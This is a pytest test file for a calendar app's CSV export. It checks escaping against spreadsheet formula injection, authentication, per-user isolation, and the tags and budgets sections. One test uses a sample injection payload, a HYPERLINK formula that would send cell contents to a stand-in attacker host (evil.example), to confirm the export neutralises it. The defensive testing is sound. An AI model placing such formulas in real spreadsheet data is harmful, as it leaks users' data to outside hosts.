"""CSV export tests."""

import csv
import io

import pytest

from app.services.csv_export import TAGS_MARKER, escape_cell, unescape_cell


def _event_rows(text: str) -> list[dict]:
    """Parse just the events section of a backup (up to the # TAGS marker)."""
    lines = []
    for line in text.splitlines():
        if line.strip() == TAGS_MARKER or line.strip() == "":
            break
        lines.append(line)
    return list(csv.DictReader(io.StringIO("\n".join(lines))))


def _section(text: str, marker: str) -> list[dict]:
    """Parse the rows of a marked section (# TAGS or # BUDGETS)."""
    lines: list[str] = []
    collecting = False
    for line in text.splitlines():
        if line.strip() == marker:
            collecting = True
            continue
        if collecting:
            if line.strip().startswith("#") or (line.strip() == "" and lines):
                break
            if line.strip():
                lines.append(line)
    return list(csv.DictReader(io.StringIO("\n".join(lines))))


@pytest.mark.parametrize(
    ("text", "cell"),
    [
        ("=1+1", "'=1+1"),
        ("+61 400 000 000", "'+61 400 000 000"),
        ("-2 days", "'-2 days"),
        ("@home", "'@home"),
        ("\t=1+1", "'\t=1+1"),
        ("\r=1+1", "'\r=1+1"),
        ("\n=1+1", "'\n=1+1"),
        ("\uff1d1+1", "'\uff1d1+1"),  # full-width =
        ("'Twas", "''Twas"),
        ("Lunch = rest", "Lunch = rest"),
        ("", ""),
    ],
)
def test_escape_cell_round_trips(text: str, cell: str) -> None:
    assert escape_cell(text) == cell
    assert unescape_cell(cell) == text


def test_export_escapes_text_cells_but_not_numbers(auth_client) -> None:
    tag_ids = [
        auth_client.post("/tags", json={"name": name}).json()["id"] for name in ("@home", "Family")
    ]
    auth_client.post(
        "/events",
        json={
            "title": '=HYPERLINK("https://evil.example/?"&A1)',
            "description": "+61 400 000 000",
            "start_at": "2026-01-05T09:00:00+00:00",
            "end_at": "2026-01-05T10:00:00+00:00",
            "costs": [{"resource_key": "energy", "estimated_amount": "-2"}],
            "tag_ids": tag_ids,
        },
    )
    row = _event_rows(auth_client.get("/events/export.csv").text)[0]
    assert row["title"] == '\'=HYPERLINK("https://evil.example/?"&A1)'
    assert row["description"] == "'+61 400 000 000"
    assert row["tags"] == "'@home;Family"
    assert row["energy_estimated"] == "-2.00"  # numbers are never escaped


def test_export_requires_auth(client) -> None:
    assert client.get("/events/export.csv").status_code == 401


def _log_actuals(client, event_id: str, occurrence_start: str, **amounts: str) -> None:
    resp = client.put(
        f"/events/{event_id}/actuals",
        json={
            "occurrence_start": occurrence_start,
            "actuals": [{"resource_key": k, "actual_amount": v} for k, v in amounts.items()],
        },
    )
    assert resp.status_code == 200


def test_export_headers_and_content(sydney_client) -> None:
    tid = sydney_client.post("/tags", json={"name": "Family", "kind": "people"}).json()["id"]
    eid = sydney_client.post(
        "/events",
        json={
            "title": "Client meeting",
            "start_at": "2026-01-05T09:00:00+11:00",
            "end_at": "2026-01-05T11:00:00+11:00",
            "rrule": "FREQ=WEEKLY",
            "costs": [
                {"resource_key": "energy", "estimated_amount": "3"},
                {"resource_key": "money", "estimated_amount": "40"},
            ],
            "tag_ids": [tid],
        },
    ).json()["id"]
    _log_actuals(sydney_client, eid, "2026-01-11T22:00:00Z", energy="5")
    resp = sydney_client.get("/events/export.csv")
    assert resp.status_code == 200
    assert resp.headers["content-type"].startswith("text/csv")
    assert "attachment" in resp.headers["content-disposition"]

    rows = _event_rows(resp.text)
    assert len(rows) == 1
    row = rows[0]
    assert row["title"] == "Client meeting"
    assert row["tz"] == "Australia/Sydney"
    assert row["duration_hours"] == "2.0"
    assert row["rrule"] == "FREQ=WEEKLY"
    assert row["energy_estimated"] == "3.00"
    # A series' actuals belong to single occurrences, which one row per event can't hold.
    assert row["energy_actual"] == ""
    assert row["money_estimated"] == "40.00"
    assert row["money_actual"] == ""
    assert row["tags"] == "Family"


def test_export_writes_a_one_off_events_actuals(sydney_client) -> None:
    eid = sydney_client.post(
        "/events",
        json={
            "title": "Dinner",
            "start_at": "2026-01-09T19:00:00+11:00",
            "end_at": "2026-01-09T21:00:00+11:00",
            "costs": [{"resource_key": "money", "estimated_amount": "80"}],
        },
    ).json()["id"]
    _log_actuals(sydney_client, eid, "2026-01-09T08:00:00Z", energy="-2", money="95.50")

    row = _event_rows(sydney_client.get("/events/export.csv").text)[0]

    assert row["energy_estimated"] == ""
    assert row["energy_actual"] == "-2.00"
    assert row["money_estimated"] == "80.00"
    assert row["money_actual"] == "95.50"


def test_export_empty(auth_client) -> None:
    resp = auth_client.get("/events/export.csv")
    assert resp.status_code == 200
    assert _event_rows(resp.text) == []


def test_export_isolation(client) -> None:
    from tests.conftest import register_and_login

    register_and_login(client, "a@example.com")
    client.post(
        "/events",
        json={
            "title": "A-event",
            "start_at": "2026-01-05T09:00:00+00:00",
            "end_at": "2026-01-05T10:00:00+00:00",
        },
    )
    client.post("/auth/logout")
    client.cookies.clear()

    register_and_login(client, "b@example.com")
    assert _event_rows(client.get("/events/export.csv").text) == []  # B sees none of A's events


def test_export_includes_event_id_and_exdates(auth_client) -> None:
    eid = auth_client.post(
        "/events",
        json={
            "title": "Standup",
            "start_at": "2026-01-05T09:00:00+00:00",
            "end_at": "2026-01-05T09:30:00+00:00",
            "rrule": "FREQ=WEEKLY",
        },
    ).json()["id"]
    auth_client.post(
        f"/events/{eid}/cancel-occurrence",
        json={"occurrence_start": "2026-01-12T09:00:00Z"},
    )
    row = _event_rows(auth_client.get("/events/export.csv").text)[0]
    assert row["id"] == eid
    assert "2026-01-12T09:00:00" in row["exdates"]


def test_export_tags_section_carries_kind_colour_and_defaults(auth_client) -> None:
    auth_client.post(
        "/tags",
        json={
            "name": "Boss",
            "kind": "people",
            "color": "#ff0000",
            "default_energy": "2",
            "default_money": "10",
        },
    )
    tag = next(
        t
        for t in _section(auth_client.get("/events/export.csv").text, TAGS_MARKER)
        if t["name"] == "Boss"
    )
    assert tag["kind"] == "people"
    assert tag["color"] == "#ff0000"
    assert tag["default_energy"] == "2.00"
    assert tag["default_money"] == "10.00"


def test_export_budgets_section(auth_client) -> None:
    tid = auth_client.post("/tags", json={"name": "Work"}).json()["id"]
    auth_client.post(
        "/budgets",
        json={"resource_key": "energy", "granularity": "week", "limit_amount": "20", "tag_id": tid},
    )
    auth_client.post(
        "/budgets",
        json={"resource_key": "money", "granularity": "month", "limit_amount": "500"},
    )
    budgets = _section(auth_client.get("/events/export.csv").text, "# BUDGETS")
    by_resource = {b["resource_key"]: b for b in budgets}
    assert by_resource["energy"]["granularity"] == "week"
    assert by_resource["energy"]["limit_amount"] == "20.00"
    assert by_resource["energy"]["tag"] == "Work"
    assert by_resource["money"]["tag"] == ""
